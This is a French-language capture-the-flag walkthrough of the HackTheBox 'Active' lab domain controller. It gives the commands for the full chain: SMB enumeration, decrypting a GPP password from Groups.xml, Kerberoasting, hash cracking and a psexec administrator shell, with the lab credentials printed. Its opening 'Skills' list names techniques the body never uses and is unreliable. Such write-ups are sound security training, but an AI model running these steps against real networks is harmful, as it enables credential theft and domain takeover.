---
description: >-
  Active HackTheBox Easy Windows machine writeup covering SMB enumeration and privilege escalation, with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Active HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/148" %}

{% hint style="warning" %}
**Skills**:

* SMB Enumeration
* Cracking ZIp Password Protected File (fcrackzip)
* Cracking and reading .PFX File (crackpkcs12)
* Gaining SSL access with Evil-WinRM
* Information Leakage - Reading the user's Powershell history (User Pivoting)
* Abusing LAPS to get passwords (Get-LAPSPasswords.ps1) \[Privilege Escalation]
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2089).png" alt=""><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2090).png" alt=""><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**\
Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap :

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.10.100 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2091).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractport :**\
Utilisation de la fonction extractport pour afficher de manière synthétique les ports ouverts et les copier dans le presse-papiers.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2092).png" alt=""><figcaption></figcaption></figure></div>

**Scan de la version des ports avec Nmap :**\
Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p53,88,135,139,389,445,464,593,636,3268,3269,5722,9389,47001,49152,49153,49154,49155,49157,49158,49165,49168,49173 10.10.10.100 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2093).png" alt=""><figcaption></figcaption></figure>

## **Enumeration et Exploitation :**

### **Enumeration SMB:**

Utiliser crackmapexec pour énumérer les systèmes et trouver le nom de domaine.

```bash
crackmapexec smb 10.10.10.100
```

<figure><img src="../../../.gitbook/assets/image (1643).png" alt=""><figcaption></figcaption></figure>

#### **Réglage de l'Heure avec NTP:**

Ajuster l'heure de la machine cible pour eviter des problèmes

```bash
ntpdate 10.10.10.100
```

<figure><img src="../../../.gitbook/assets/image (2099).png" alt=""><figcaption></figcaption></figure>

#### Configuration /etc/hosts:

Ajout du Contrôleur de Domaine au fichier hosts pour permettre le ping :

<figure><img src="../../../.gitbook/assets/image (1644).png" alt=""><figcaption></figcaption></figure>

### **Lister les Ressources Partagées**

Utiliser smbclient ou smbmap pour explorer les ressources partagées sur le réseau.

```bash
smbclient -L 10.10.10.100 -N
```

<figure><img src="../../../.gitbook/assets/image (1645).png" alt=""><figcaption></figcaption></figure>

```bash
smbmap -H 10.10.10.100
```

<figure><img src="../../../.gitbook/assets/image (1646).png" alt=""><figcaption></figcaption></figure>

### **Recherche de Fichiers Spécifiques**:

Explorer les répertoires à la recherche de fichiers pertinents

```bash
smbmap -H 10.10.10.100 -r Replication
```

<figure><img src="../../../.gitbook/assets/image (1647).png" alt=""><figcaption></figcaption></figure>

```bash
smbmap -H 10.10.10.100 -r Replication/active.htb
```

<figure><img src="../../../.gitbook/assets/image (1648).png" alt=""><figcaption></figcaption></figure>

On identifie le fichier `groups.xml` qui peut contenir des informations confidentielles.

```bash
smbmap -H 10.10.10.100 --download Replication/active.htb/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Preferences/Groups/Groups.xml
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1649).png" alt=""><figcaption></figcaption></figure></div>

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1650).png" alt=""><figcaption></figcaption></figure></div>

### **Décryptage de Mot de Passe:**

Utiliser `gpp-decrypt` pour décrypter les mots de passe stockés.

```bash
gpp-decrypt 'edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ'
```

<figure><img src="../../../.gitbook/assets/image (1651).png" alt=""><figcaption></figcaption></figure>

### **Validation des Identifiants:**

Utiliser crackmapexec pour vérifier si les identifiants sont valides

```bash
crackmapexec smb 10.10.10.100 -u 'SVC_TGS' -p 'GPPstillStandingStrong2k18'
```

<figure><img src="../../../.gitbook/assets/image (1652).png" alt=""><figcaption></figcaption></figure>

### **Exploration des Permissions:**

Utiliser crackmapexec et smbmap pour explorer les permissions sur les partages réseau.

```bash
crackmapexec smb 10.10.10.100 -u 'SVC_TGS' -p 'GPPstillStandingStrong2k18' --shares
```

<figure><img src="../../../.gitbook/assets/image (1654).png" alt=""><figcaption></figcaption></figure>

### Obtention du Flag 'user.txt':

```bash
smbmap -H 10.10.10.100 -u 'SVC_TGS' -p 'GPPstillStandingStrong2k18' -r Users
```

<figure><img src="../../../.gitbook/assets/image (1656).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1657).png" alt=""><figcaption></figcaption></figure>

### **Connexion au Contrôleur de Domaine:**

Utilisation de rpcclient pour se connecter au Contrôleur de Domaine et explorer les utilisateurs et les groupes :

```bash
rpcclient -U "SVC_TGS%GPPstillStandingStrong2k18" 10.10.10.100
```

<figure><img src="../../../.gitbook/assets/image (2095).png" alt=""><figcaption></figcaption></figure>

#### - Pour identifier les membres du groupe admin :

```bash
rpcclient -U "SVC_TGS%GPPstillStandingStrong2k18" 10.10.10.100 -c 'querygroupmem 0x200'
```

#### - Pour obtenir les utilisateurs dans un groupe spécifique :

```bash
rpcclient -U "SVC_TGS%GPPstillStandingStrong2k18" 10.10.10.100 -c 'queryuser 0x1f4'
```

<figure><img src="../../../.gitbook/assets/image (2096).png" alt=""><figcaption></figcaption></figure>

#### - Pour énumérer les descriptions de tous les utilisateurs :

```bash
rpcclient -U "SVC_TGS%GPPstillStandingStrong2k18" 10.10.10.100 -c 'querydispinfo'
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2097).png" alt=""><figcaption></figcaption></figure></div>

## Vulnerability [Kerberoast](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/kerberoast):

La vulnérabilité Kerberoast est exploitée avec succès via la commande suivante :

```bash
GetUserSPNs.py active.htb/SVC_TGS:GPPstillStandingStrong2k18
```

Cette commande permet de récupérer un ticket de service Grant-Ticketing Service (TGS) exploitant la vulnérabilité.

Ensuite, pour obtenir un hash administrateur, le paramètre -request est ajouté à la commande:

```bash
GetUserSPNs.py active.htb/SVC_TGS:GPPstillStandingStrong2k18 -request
```

<figure><img src="../../../.gitbook/assets/image (2101).png" alt=""><figcaption></figcaption></figure>

## **Exploitation Finale :**

### **Cracking des Hashes:**

Utiliser John pour tenter de cracker les hashes obtenus

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

<figure><img src="../../../.gitbook/assets/image (2102).png" alt=""><figcaption></figcaption></figure>

### **Validation des Identifiants:**

Utiliser crackmapexec pour valider les identifiants obtenus

```bash
crackmapexec smb 10.10.10.100 -u 'Administrator' -p 'Ticketmaster1968'
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2103).png" alt=""><figcaption></figcaption></figure></div>

### **Exécution du Psexec:**

Utiliser psexec.py pour obtenir un shell interactif en tant qu'administrateur.

```bash
psexec.py active.htb/Administrator:Ticketmaster1968@10.10.10.100 cmd.exe
```

<figure><img src="../../../.gitbook/assets/image (2104).png" alt=""><figcaption></figcaption></figure>

### **Obtention de la Flag Finale:**

Réussir à obtenir la flag finale une fois l'accès administrateur est acquis.

<figure><img src="../../../.gitbook/assets/image (2105).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1410).png" alt="" width="563"><figcaption></figcaption></figure>
